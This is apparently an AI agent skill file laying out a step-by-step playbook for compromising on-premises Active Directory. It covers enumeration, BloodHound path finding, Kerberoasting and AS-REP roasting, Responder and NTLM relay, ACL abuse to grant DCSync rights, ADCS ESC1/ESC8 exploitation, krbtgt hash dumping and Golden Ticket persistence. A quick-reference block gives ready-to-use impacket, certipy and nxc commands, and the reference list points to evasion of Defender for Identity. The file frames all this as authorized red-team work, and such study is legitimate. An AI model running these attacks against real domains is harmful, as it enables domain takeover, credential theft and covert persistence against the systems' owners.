---
name: active-directory-attacks
description: "Attack on-prem AD: BloodHound, roasting, ACL, ADCS abuse."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux, macos]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [active-directory, kerberos, bloodhound, adcs, red-team]
    related_skills: [netexec, lateral-movement, persistence, goad-lab]
---

# Active Directory Attacks

End-to-end methodology for an authorized internal AD assessment: enumerate, collect
attack paths, harvest credentials, escalate through ACL and ADCS abuse, and prove
Domain Admin. Depth for every phase lives in `references/`; this file is the order of
operations and the stop conditions.

## When to Use

- Internal engagement with a domain-joined foothold or valid low-privilege domain creds.
- You need AD path enumeration, Kerberos roasting, NTLM relay, or ADCS escalation.
- A GOAD or similar lab run needs a repeatable attack order.

Don't use for standalone Windows host privesc (see `windows-privesc`), for pure
lateral movement once creds exist (see `lateral-movement`), or for cloud-only Entra ID
tenants.

## Prerequisites

- `nxc`, `impacket`, `bloodhound-python`, `certipy`, `responder` on the attack host;
  BloodHound CE for graph analysis.
- Domain name, DC address, and a starting credential or null session.
- Confirmed clock sync to the DC (`ntpdate <dc>`), since Kerberos rejects skew over 5 minutes.
- RoE that names the allowed noise level: spraying, relay, and coercion all alert loudly.

## Procedure

1. Baseline access. Validate creds and reachability before anything else.
   `nxc smb <dc> -u <user> -p <pass> -d <domain>` must return `[+]` and the domain name.
   Criterion: one working auth path, or explicit confirmation that only null/guest works.
2. Enumerate the domain surface: users, groups, computers, trusts, password policy.
   Use `nxc ldap <dc> -u <u> -p <p> --users --groups --trusted-for-delegation --pass-pol`.
   Criterion: user list, lockout threshold, and any trust relationships written down.
3. Collect BloodHound data, stealth-first. The collector needs an FQDN for the DC and a
   name server: `bloodhound-python -d <domain> -u <u> -p <p> -dc <dc-fqdn> -ns <dc-ip>
   -c DCOnly --zip`, then widen to `-c All` if noise is acceptable.
   Criterion: zip imported and the shortest path to Domain Admins is named.
4. Harvest credentials along the cheapest path found in step 3: Responder for NTLMv2,
   Kerberoasting for SPN accounts, AS-REP roasting for pre-auth-disabled users.
   Criterion: at least one crackable hash, or a documented reason none exist.
5. Crack offline (`hashcat -m 13100` for TGS, `-m 18200` for AS-REP) and retest every hit
   against SMB and WinRM. Criterion: each cracked secret tried, results recorded.
6. Escalate over ACL edges: GenericAll, WriteDACL, ForceChangePassword, AddMember,
   targeted Kerberoast. Grant yourself DCSync via `WriteDacl` on the domain object.
   Criterion: each edge exploited or explicitly ruled out.
7. Run ADCS: `certipy find -u <u> -p <p> -dc-ip <dc> -vulnerable -stdout` (the binary is
   `certipy-ad` on Kali packages), then exploit ESC1 (SAN + client auth) or ESC8 (relay to
   Web Enrollment). Criterion: certificate auth returns a TGT, or ADCS is confirmed
   absent/unreachable.
8. Prove impact: DCSync `krbtgt` and a DA account, then a Golden Ticket if the RoE allows
   persistence. Qualify the user as `<NETBIOS>/krbtgt` when the name is ambiguous.
   Criterion: `secretsdump` returns the `krbtgt` NTLM hash.

Full command detail: the table at the end of this file.

## Quick Reference

```
nxc smb <dc> -u <u> -p <p> -d <domain>
bloodhound-python -d <domain> -u <u> -p <p> -dc <dc-fqdn> -ns <dc-ip> -c DCOnly --zip
impacket-GetUserSPNs <domain>/<u>:<p> -dc-ip <dc> -request
impacket-GetNPUsers <domain>/ -dc-ip <dc> -usersfile users.txt -no-pass
certipy-ad find -u <u>@<domain> -p <p> -dc-ip <dc> -vulnerable -stdout
impacket-dacledit -action write -rights DCSync -principal <u> -target-dn "DC=<d>,DC=<tld>" <domain>/<da>:<p>
impacket-ntlmrelayx -t ldaps://<dc> --delegate-access --escalate-user <u>
impacket-secretsdump <domain>/<u>:<p>@<dc> -just-dc-user <NETBIOS>/krbtgt
```

## Pitfalls

- Spraying above the lockout threshold locks accounts mid-engagement. Read the policy first,
  then spray one password with `--continue-on-success`.
- BloodHound `-c All` generates session data for every host; on a big domain this is
  thousands of connections and MDI will flag it.
- Kerberoasting fails silently against accounts with AES-only keys on some tooling; use
  `impacket-GetUserSPNs` output before assuming the account is safe.
- ESC8 needs the Web Enrollment endpoint up. Absence of the endpoint is not absence of ESC8.
- `ntlmrelayx` needs SMB signing off and, for LDAP, LDAP signing off; check both.
- Golden Tickets survive password resets. Note the reset schedule before claiming persistence.
- In a multi-domain forest, the credential's domain must match the host's domain. The failure
  is STATUS_TRUSTED_RELATIONSHIP_FAILURE, which reads like a bad password but is not.
- `bloodhound-python -dc` wants the DC FQDN, not the IP, and needs `-ns <dc-ip>` if the domain
  does not resolve. Without `--zip` it scatters JSON into the working directory.
- Impacket's `-just-dc-user` can fail with ERROR_DS_NAME_ERROR_NOT_UNIQUE on a short name;
  qualify it as `<NETBIOS>/<user>`.
- A roasted hash that survives rockyou is normal on randomized-password builds; move to rules
  or a targeted mask before calling it uncrackable.

## Verification

- `nxc smb <dc> -u <u> -p <p>` prints `(Pwn3d!)` for the account you escalated.
- `impacket-secretsdump ... -just-dc-user krbtgt` returns a hash.
- `certipy auth -pfx <cert>.pfx -dc-ip <dc>` returns a TGT.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/01-reconnaissance.md` | Enumeration commands, BloodHound collection |
| `references/02-credential-harvesting.md` | Responder, relay, roasting |
| `references/03-privilege-escalation-within-ad.md` | ACL abuse, DCSync rights |
| `references/04-adcs-abuse-esc1-through-esc15.md` | ADCS escalation paths |
| `references/05-lateral-movement.md` | AD-side movement |
| `references/06-persistence.md` | Tickets, AdminSDHolder |
| `references/07-forest-and-trust-attacks.md` | Trust abuse |
| `references/08-hybrid-ad-entra-id-azure-ad-pivots.md` | Cloud pivots |
| `references/09-detection-evasion-mdi-defender-for-identity.md` | MDI evasion |
| `references/10-engagement-cheatsheet.md` | One-page command sheet |
| `references/11-key-references.md` | External reading |
